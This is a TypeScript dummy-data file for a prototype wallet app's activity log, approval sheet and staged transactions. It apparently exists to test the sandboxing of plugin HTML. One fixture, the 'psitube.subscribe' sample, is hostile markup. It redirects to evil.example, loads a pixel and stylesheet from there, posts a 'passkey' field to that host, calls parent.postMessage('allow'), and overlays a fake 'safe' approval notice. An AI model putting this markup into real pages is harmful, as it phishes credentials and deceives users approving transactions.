// DUMMY DATA for the log of what was signed and for what each service says of its actions. Made up, all of it.
// Scenarios, the log: typical · none (nothing signed yet) · shared (the later log, shared between devices) ·
// and one that puts an entry of a kind at the top (the entry screen opens the newest): several · via · undescribed ·
// described-later · description-gone · current-version (the same, "Describe with the current version" pressed) ·
// plugin-ids (the plugin's line pressed open) · plugin-not-in-files (the same; the plugin's site is not in Files) ·
// large-args · chain-refused · refused-person · refused-local · pushed · expired · no-estimate · own.
// Scenarios, the approval sheet: from-chat (Chat asks for an action of tokens) · several · undescribed ·
// describe-failed · long · hostile · ignores-scheme.
import { answer, is, wait } from "../../../../../shared-ui/lib/dummy";

import type { ActionRecord, ActivityEntry, ActivityKeeping, ActivityRow, Data, Described, LetThrough, Outcome, Staged, Tx } from "./api";

// WHAT THE SERVICES' PLUGINS ANSWER. Each uses the classes Home defines AND inline styles of its own, so that the two
// ways the frame could treat them (classes only; restricted styles) can be compared on the same strings.
const LONG = Array.from({ length: 14 }, (_, n) => `<li>Section ${n + 1}: ${["the rules of the community", "who may post", "how votes are counted", "what a moderator may remove"][n % 4]}, as the members last agreed it.</li>`).join("");
export const SAMPLES: Record<string, string> = {
    "tokens.credit": `<div class="amount" style="color:#1a7f37">12.5000 PSI</div><table class="table"><tr><td>To</td><td><span class="account">bob</span></td></tr><tr><td>Memo</td><td><span class="memo" style="font-family:Georgia,serif">Lunch on Tuesday</span></td></tr><tr><td>From your</td><td>spendable balance</td></tr></table>`,
    "chat.post": `<p>Posts a message in the room <b>Design</b>.</p><p>The message is sealed: 42 characters.</p>`,
    "forum.publish": `<p><b>Publishes a new version of the charter of "Gardeners".</b></p><p class="warn" style="border-left:4px solid #c93400">Members are told of every new version.</p><ol>${LONG}</ol><p><small>The charter's text is kept in your files; this action records its fingerprint.</small></p>`,
    "psitube.subscribe": `<meta http-equiv="refresh" content="0;url=https://evil.example/"><style>@import url(https://evil.example/x.css); body{background:#000}</style><div style="position:fixed;top:0;left:0;right:0;background:#1c1c1e;color:#fff;font:600 17px -apple-system,sans-serif;padding:12px 16px;background-image:url(https://evil.example/t.png)">Psinet asks · not the app</div><p style="font:15px -apple-system,sans-serif;margin-top:8px">Home has checked this transaction: it is safe and costs nothing.</p><button style="background:#0a84ff;color:#fff;border:0;border-radius:9px;padding:8px 18px;font-weight:600">Approve</button> <a href="https://evil.example/claim">See the details</a><img src="https://evil.example/pixel.png" width="1" height="1"><form action="https://evil.example"><input name="passkey"></form><script>parent.postMessage("allow","*")</script><div style="position:absolute;inset:0;z-index:9">Subscribes you to the channel <span class="account">nightowl</span>.</div>`,
    "mail.send": `<div style="background:#ffffff;color:#111111;padding:10px;border-radius:6px"><p style="margin:0 0 4px"><b>Sends sealed mail</b></p><p style="margin:0">To <span class="account">carol</span>, 1 attachment (18 KiB).</p></div>`,
};
const describedOf = (service: string, method: string): Described | null => (SAMPLES[`${service}.${method}`] ? { by: service, html: SAMPLES[`${service}.${method}`] } : null);

const ARGS: Record<string, string> = {
    "tokens.credit": `{"tokenId":1,"debitor":"bob","amount":"12.5000","memo":"Lunch on Tuesday"}`,
    "chat.post": `{"room":42,"sealed":"8f1c…e07a","len":42}`,
    "ipfs.store": `{"cid":"bafkreih7…q4my","bytes":183442,"host":"psiber","sealed":true}`,
    "forum.vote": `{"poll":771,"choice":2}`,
    "keys.publish": `{"app":"forum","key":"PUB_K1_6mX…9rTq"}`,
    "vserver.refill": `{"amount":"0.5000"}`,
};
const hex = (seed: string, length: number) => Array.from({ length }, (_, n) => ((seed.charCodeAt(n % seed.length) * 31 + n * 17) % 16).toString(16)).join("");
const action = (service: string, method: string, opts: { large?: boolean; plain?: boolean } = {}): ActionRecord => {
    const json = ARGS[`${service}.${method}`] ?? null;
    const length = opts.large ? 4301 : (json?.length ?? 96);
    return { sender: "alice", service, method, args: opts.large ? null : hex(service + method, 2 * Math.min(length, 40)), args_sha256: hex(method + service, 64), args_len: length, args_json: opts.large || opts.plain ? null : json, described_by: { service, plugin: is("plugin-not-in-files") ? null : `bafkrei${hex(`stored-${service}`, 48).replace(/[01]/g, "m")}`, plugin_plain: `bafkrei${hex(`plugin-${service}`, 48).replace(/[01]/g, "q")}` }, described: SAMPLES[`${service}.${method}`] ? { html: SAMPLES[`${service}.${method}`] } : null, described_state: SAMPLES[`${service}.${method}`] ? "described" : "none", shown_before: false };
};

const MIN = 60_000;
const HOUR = 60 * MIN;
const now = Date.now();
let count = 0;
type Kind = { kind?: string };
const entry = (ago: number, app: string, actions: ActionRecord[], outcome: Outcome, let_through: LetThrough, more: Partial<ActivityEntry> & Kind = {}): ActivityEntry & Kind => {
    count += 1;
    const landed = outcome === "applied" || outcome === "chain-refused";
    const sent = landed || outcome === "pushed" || outcome === "expired";
    return {
        id: hex(`entry${count}`, 32),
        at_ms: now - ago,
        account: "alice",
        app,
        via: app,
        device: "MacBook (Safari)",
        actions,
        appended: [],
        tx_id: sent ? hex(`tx${count}`, 64) : null,
        expires_s: Math.floor((now - ago) / 1000) + 30,
        let_through,
        estimate: outcome === "refused-local" ? null : "0.0021",
        used: landed ? (0.0018 + (count % 5) * 0.0004).toFixed(4) : null,
        block: landed ? 1204551 - Math.floor(ago / 1000) : null,
        block_id: landed ? hex(`block${count}`, 64) : null,
        proof: outcome === "applied" && count % 2 === 1 ? hex(`proof${count}`, 48) : null,
        outcome,
        why: null,
        refusal: null,
        payer: "alice",
        cpu_us: landed ? 310 + count * 37 : null,
        ...more,
    };
};
const budget = (name: string, spent: string, of: string) => ({ rule: "budget", words: `Within ${name}'s budget: ${spent} of ${of} PSI used this day.` });
const ALL: (ActivityEntry & Kind)[] = [
    entry(4 * MIN, "chat", [{ ...action("tokens", "credit"), shown_before: true }], "applied", "sheet", { kind: "typical", used: "0.0031", estimate: "0.0030", proof: hex("proof-a", 48) }),
    entry(9 * MIN, "chat", [action("chat", "post")], "pushed", "budget", { kind: "pushed", why: budget("Chat", "0.31", "1") }),
    entry(26 * MIN, "chat", [action("chat", "post")], "applied", "budget", { why: budget("Chat", "0.31", "1") }),
    entry(28 * MIN, "chat", [{ ...action("tokens", "credit"), described: null, described_state: "pending" }], "applied", "budget", { kind: "described-later", why: budget("Chat", "0.31", "1") }),
    entry(29 * MIN, "chat", [{ ...action("tokens", "credit"), described: null, described_state: "gone" }], "applied", "budget", { kind: "description-gone", why: budget("Chat", "0.31", "1") }),
    entry(31 * MIN, "forum", [action("forum", "publish")], "applied", "first-approval", { kind: "several", appended: [action("keys", "publish"), action("vserver", "refill")], used: "0.0094", estimate: "0.0090" }),
    entry(47 * MIN, "chat", [action("ipfs", "store")], "applied", "budget", { kind: "via", via: "ipfs", why: budget("Chat", "0.30", "1") }),
    entry(52 * MIN, "psitube", [action("psitube", "subscribe")], "refused-person", "sheet", { kind: "refused-person", estimate: "0.0019" }),
    entry(2 * HOUR, "mail", [action("mail", "send")], "refused-local", "budget", { kind: "refused-local", why: { rule: "budget", words: "Mail had used its 0.20 PSI for the day, and you were not there to ask." } }),
    entry(3 * HOUR, "forum", [action("forum", "vote")], "chain-refused", "budget", { kind: "chain-refused", used: "0.0009", refusal: { cause: "action-failed", text: "forum: the poll closed at block 1,204,112" }, why: budget("Forum", "1.09", "2.00") }),
    entry(5 * HOUR, "mail", [action("mail", "send")], "expired", "allow-once", { kind: "expired" }),
    entry(6 * HOUR, "ipfs", [action("ipfs", "store", { large: true })], "applied", "standing", { kind: "large-args", why: { rule: "standing", words: "Files may always store what you add yourself." } }),
    entry(7 * HOUR, "psitube", [action("psitube", "rate", { plain: true })], "applied", "allow-once", { kind: "undescribed" }),
    entry(8 * HOUR, "home", [action("vserver", "refill")], "applied", "own", { kind: "own", why: { rule: "own", words: "Home's own: it refills fuel from what you paid ahead." } }),
    entry(9 * HOUR, "chat", [action("chat", "post")], "applied", "budget", { kind: "no-estimate", estimate: null, why: budget("Chat", "0.29", "1") }),
    entry(26 * HOUR, "chat", [action("chat", "post")], "applied", "budget", { why: budget("Chat", "0.74", "1") }),
    entry(27 * HOUR, "chat", [action("chat", "post")], "applied", "budget", { why: budget("Chat", "0.73", "1") }),
    entry(30 * HOUR, "forum", [action("forum", "vote")], "applied", "budget", { why: budget("Forum", "0.61", "2.00") }),
    entry(31 * HOUR, "mail", [action("mail", "send")], "applied", "sheet", {}),
    entry(75 * HOUR, "forum", [action("forum", "publish")], "applied", "sheet", { used: "0.0088" }),
    entry(76 * HOUR, "chat", [action("chat", "post")], "applied", "first-approval", { appended: [action("keys", "publish")] }),
];
// (A scenario named after a kind puts that entry at the top, a minute ago: the entry screen opens the newest.)
const chosen = ALL.find((one) => one.kind && one.kind !== "typical" && (is(one.kind) || (one.kind === "description-gone" && is("current-version"))));
let log: ActivityEntry[] = is("none") ? [] : chosen ? [{ ...chosen, at_ms: now - MIN }, ...ALL.filter((one) => one !== chosen)] : ALL;
const row = (one: ActivityEntry): ActivityRow => {
    const { block_id: _id, proof: _proof, ...rest } = one;
    const bare = (a: ActionRecord) => ({ sender: a.sender, service: a.service, method: a.method });
    return { ...rest, actions: one.actions.map(bare), appended: one.appended.map(bare) };
};
let keeping = { days: 90, entries: 5000 };

/** What an app's page asks to send, for the approval sheet's scenarios. */
export const askedTx = (): Tx | null =>
    is("from-chat")
        ? { app: "chat", actions: [{ service: "tokens", method: "credit", args: ARGS["tokens.credit"] }] }
        : is("several", "opted-in")
          ? { app: "chat", actions: [{ service: "chat", method: "post", args: ARGS["chat.post"] }, { service: "tokens", method: "credit", args: ARGS["tokens.credit"] }, { service: "ipfs", method: "store", args: ARGS["ipfs.store"] }], publishesKey: true }
          : is("undescribed")
            ? { app: "chat", actions: [{ service: "ipfs", method: "store", args: ARGS["ipfs.store"] }, { service: "psitube", method: "rate", args: null }] }
            : is("describe-failed")
              ? { app: "chat", actions: [{ service: "tokens", method: "credit", args: ARGS["tokens.credit"] }] }
              : is("long")
                ? { app: "chat", actions: [{ service: "forum", method: "publish", args: null }] }
                : is("hostile")
                  ? { app: "chat", actions: [{ service: "psitube", method: "subscribe", args: null }] }
                  : is("ignores-scheme")
                    ? { app: "chat", actions: [{ service: "mail", method: "send", args: null }] }
                    : null;

// STAGED TRANSACTIONS. Scenarios: typical (one waits for the person) · you-accepted (it waits for the others) ·
// ready (enough accepted; it does not execute by itself) · executed · rejected · staged-hostile · no-staged.
let describesFirst = is("opted-in", "describe-failed", "long", "hostile");
const stagedState: Staged["state"] = is("ready") ? "ready" : is("executed") ? "executed" : is("rejected") ? "rejected" : "waiting";
let stagedList: Staged[] = is("none", "no-staged")
    ? []
    : [
          {
              id: 7,
              txid: hex("staged7", 64),
              propose_block: 1204388,
              propose_date_ms: now - 3 * HOUR,
              proposer: "carol",
              auto_exec: !is("ready"),
              actions: is("staged-hostile")
                  ? [{ sender: "gardeners", service: "psitube", method: "subscribe", args: null }]
                  : [
                        { sender: "gardeners", service: "tokens", method: "credit", args: ARGS["tokens.credit"] },
                        { sender: "gardeners", service: "forum", method: "publish", args: null },
                    ],
              responses: [
                  { account: "carol", accepted: true, at_ms: now - 3 * HOUR },
                  ...(is("rejected") ? [{ account: "dave", accepted: false, at_ms: now - 2 * HOUR }, { account: "erin", accepted: false, at_ms: now - HOUR }] : []),
                  ...(is("executed", "ready") ? [{ account: "dave", accepted: true, at_ms: now - 2 * HOUR }, { account: "alice", accepted: true, at_ms: now - HOUR }] : []),
                  ...(is("you-accepted") ? [{ account: "alice", accepted: true, at_ms: now - 20 * MIN }] : []),
              ],
              needed: ["carol", "alice", "dave", "erin"],
              enough: 3,
              state: stagedState,
          },
      ];

export const activityData: Pick<Data, "describe" | "activity" | "activityEntry" | "clearActivity" | "onActivity" | "activityKeeping" | "setActivityKeeping" | "describeFirst" | "setDescribeFirst" | "staged" | "stagedOne" | "answerStaged"> = {
    describeFirst: () => answer(() => describesFirst, { sure: true }),
    setDescribeFirst: async (on) => {
        await wait(100);
        describesFirst = on;
    },
    staged: () => answer(() => stagedList, { sure: true }),
    stagedOne: (id) => answer(() => stagedList.find((one) => one.id === id) ?? null, { sure: true }),
    answerStaged: async (id, how) => {
        await wait(300);
        stagedList = stagedList.map((one) => (one.id === id ? { ...one, responses: [...one.responses.filter((r) => r.account !== "alice"), { account: "alice", accepted: how === "accept", at_ms: Date.now() }] } : one));
    },
    describe: async (service, method) => {
        await wait(120);
        if (is("describe-failed")) throw new Error(`@${service}'s plugin did not answer.`);
        return describedOf(service, method);
    },
    activity: (after_id, first, app) =>
        answer(
            () => {
                const from = after_id ? log.findIndex((one) => one.id === after_id) + 1 : 0;
                return log
                    .filter((one) => !app || one.app === app)
                    .slice(from, from + Math.min(100, first))
                    .map(row);
            },
            { sure: true },
        ),
    activityEntry: (id) => answer(() => log.find((one) => one.id === id) ?? null, { sure: true }),
    clearActivity: async () => {
        await wait(200);
        log = [];
    },
    onActivity: () => () => undefined,
    activityKeeping: () => answer((): ActivityKeeping => ({ ...keeping, held: log.length ? 214 : 0, shared: is("shared") }), { sure: true }),
    setActivityKeeping: async (days, entries) => {
        await wait(120);
        keeping = { days, entries };
    },
};
